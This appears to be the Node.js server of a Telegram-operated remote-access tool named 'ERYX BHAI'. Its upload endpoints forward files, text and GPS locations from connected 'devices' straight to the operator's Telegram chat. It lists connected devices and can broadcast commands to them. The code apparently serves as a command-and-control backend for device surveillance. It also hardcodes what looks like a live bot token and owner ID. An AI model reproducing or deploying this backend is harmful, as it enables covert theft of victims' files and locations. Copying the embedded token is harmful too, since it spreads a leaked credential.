const express = require('express');
const WebSocket = require('ws');
const http = require('http');
const TelegramBot = require('node-telegram-bot-api');
const { v4: uuidv4 } = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');
const axios = require('axios');

// ========== YOUR CONFIGURATION ==========
const TOKEN = '8791284814:AAEhFzexSTJhbGo8umjGDUP2RvXWEwWVUV4';
const OWNER_ID = '8284391772';
const OWNER_USERNAME = '@spicyeryx';
const PING_URL = 'https://www.google.com';

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });
const bot = new TelegramBot(TOKEN, { polling: true });
const upload = multer();

const clients = new Map();

app.use(bodyParser.json());

// ========== OWNER VERIFICATION ==========
function isOwner(chatId, username) {
  return chatId.toString() === OWNER_ID || username === OWNER_USERNAME;
}

// ========== WEB ROUTES ==========
app.get('/', (req, res) => {
  res.send(`
    <html>
    <head><title>ERYX BHAI</title></head>
    <body style="background:#000; color:#0f0; font-family:monospace; text-align:center; padding:50px;">
      <h1>🔥 ERYX BHAI 🔥</h1>
      <h2>TELEGRAM WEBX</h2>
      <p>Owner: @spicyeryx</p>
      <p>Status: ACTIVE</p>
      <p>Devices: ${clients.size} connected</p>
    </body>
    </html>
  `);
});

app.post('/uploadFile', upload.single('file'), (req, res) => {
  bot.sendDocument(OWNER_ID, req.file.buffer, {
    caption: `📁 File: ${req.file.originalname}`,
    parse_mode: 'HTML'
  });
  res.send('ok');
});

app.post('/uploadText', (req, res) => {
  bot.sendMessage(OWNER_ID, `📝 Text: ${req.body.title}\n\n${req.body.text}`, { parse_mode: 'HTML' });
  res.send('ok');
});

app.post('/uploadLocation', (req, res) => {
  bot.sendLocation(OWNER_ID, req.body.lat, req.body.lon);
  bot.sendMessage(OWNER_ID, `📍 Location from ${req.body.title}`, { parse_mode: 'HTML' });
  res.send('ok');
});

// ========== WEBSOCKET ==========
wss.on('connection', (ws, req) => {
  const clientId = uuidv4();
  ws.id = clientId;
  clients.set(clientId, { 
    ua: req.headers['user-agent'] || 'Unknown',
    connectedAt: new Date()
  });
  
  bot.sendMessage(OWNER_ID, `🔌 New device connected!\nID: ${clientId.substring(0,8)}...`);
  
  ws.on('close', () => {
    bot.sendMessage(OWNER_ID, `🔌 Device disconnected!\nID: ${clientId.substring(0,8)}...`);
    clients.delete(clientId);
  });
  
  ws.on('message', (data) => {
    const msg = data.toString();
    bot.sendMessage(OWNER_ID, `📨 Message from device:\n${msg}`);
  });
});

// ========== TELEGRAM BOT - OWNER ONLY ==========
bot.on('message', (msg) => {
  const chatId = msg.chat.id;
  const text = msg.text;
  const username = msg.from.username ? `@${msg.from.username}` : msg.from.first_name;
  
  // 🔥 BLOCK EVERYONE EXCEPT @spicyeryx 🔥
  if (!isOwner(chatId, username)) {
    bot.sendMessage(chatId, `🚫 ACCESS DENIED\n\nThis bot belongs to @spicyeryx\nFUCK OFF! Don't try again.`);
    
    bot.sendMessage(OWNER_ID, `⚠️ Unauthorized attempt!\nUser: ${username}\nID: ${chatId}\nMessage: ${text || 'None'}`);
    return;
  }
  
  // ========== OWNER COMMANDS ==========
  
  if (text === '/start' || text === '/menu') {
    bot.sendMessage(OWNER_ID, `
🔥 ERYX BHAI - WEBX BOT 🔥

Owner: @spicyeryx
Owner ID: ${OWNER_ID}
Status: ACTIVE
Devices: ${clients.size} connected

📱 Commands:
/status → Check bot health
/clients → List connected devices
/broadcast [msg] → Send to all devices
/owner → Show owner info
/ping → Test bot
    `, {
      reply_markup: {
        keyboard: [['/status', '/clients'], ['/broadcast', '/owner']],
        resize_keyboard: true
      }
    });
  }
  
  if (text === '/owner') {
    bot.sendMessage(OWNER_ID, `
👑 OWNER INFO

Username: @spicyeryx
ID: ${OWNER_ID}
Bot: ERYX BHAI
Access: Full Control

Note: Only you can use this bot.
    `);
  }
  
  if (text === '/status') {
    const uptime = process.uptime();
    const hours = Math.floor(uptime / 3600);
    const minutes = Math.floor((uptime % 3600) / 60);
    
    bot.sendMessage(OWNER_ID, `
🤖 BOT STATUS

Owner: @spicyeryx
Devices connected: ${clients.size}
Uptime: ${hours}h ${minutes}m
Port: ${process.env.PORT || 8999}
Status: RUNNING ✅
    `);
  }
  
  if (text === '/clients') {
    if (clients.size === 0) {
      bot.sendMessage(OWNER_ID, `📱 No devices connected.`);
    } else {
      let list = `📱 CONNECTED DEVICES (${clients.size})\n\n`;
      let count = 1;
      clients.forEach((value, key) => {
        list += `${count}. ID: ${key.substring(0,8)}...\n   UA: ${value.ua.substring(0,40)}\n   Time: ${value.connectedAt.toLocaleTimeString()}\n\n`;
        count++;
      });
      bot.sendMessage(OWNER_ID, list);
    }
  }
  
  if (text === '/ping') {
    bot.sendMessage(OWNER_ID, `🏓 Pong! Bot is alive.\nOwner: @spicyeryx`);
  }
  
  // Broadcast command
  if (text && text.startsWith('/broadcast')) {
    const broadcastMsg = text.replace('/broadcast', '').trim();
    if (!broadcastMsg) {
      bot.sendMessage(OWNER_ID, `Usage: /broadcast [your message]`);
      return;
    }
    
    let sent = 0;
    clients.forEach((_, clientId) => {
      const client = Array.from(wss.clients).find(c => c.id === clientId);
      if (client && client.readyState === WebSocket.OPEN) {
        client.send(`broadcast: ${broadcastMsg}`);
        sent++;
      }
    });
    
    bot.sendMessage(OWNER_ID, `📡 Broadcast sent to ${sent} device(s)\nMessage: ${broadcastMsg}`);
  }
});

// ========== KEEP ALIVE ==========
setInterval(() => {
  axios.get(PING_URL).catch(() => {});
  
  let pingCount = 0;
  clients.forEach((_, clientId) => {
    const client = Array.from(wss.clients).find(c => c.id === clientId);
    if (client && client.readyState === WebSocket.OPEN) {
      client.send('ping');
      pingCount++;
    }
  });
}, 30000);

// ========== START SERVER ==========
const PORT = process.env.PORT || 8999;
server.listen(PORT, () => {
  console.log(`🔥 ERYX BHAI Running`);
  console.log(`👑 Owner: @spicyeryx (ID: ${OWNER_ID})`);
  console.log(`🌐 Port: ${PORT}`);
  console.log(`📡 WebSocket: ws://localhost:${PORT}`);
  
  bot.sendMessage(OWNER_ID, `🚀 ERYX BHAI Bot Started!\n\nOwner: @spicyeryx\nID: ${OWNER_ID}\nPort: ${PORT}\n\nSend /menu for commands`);
});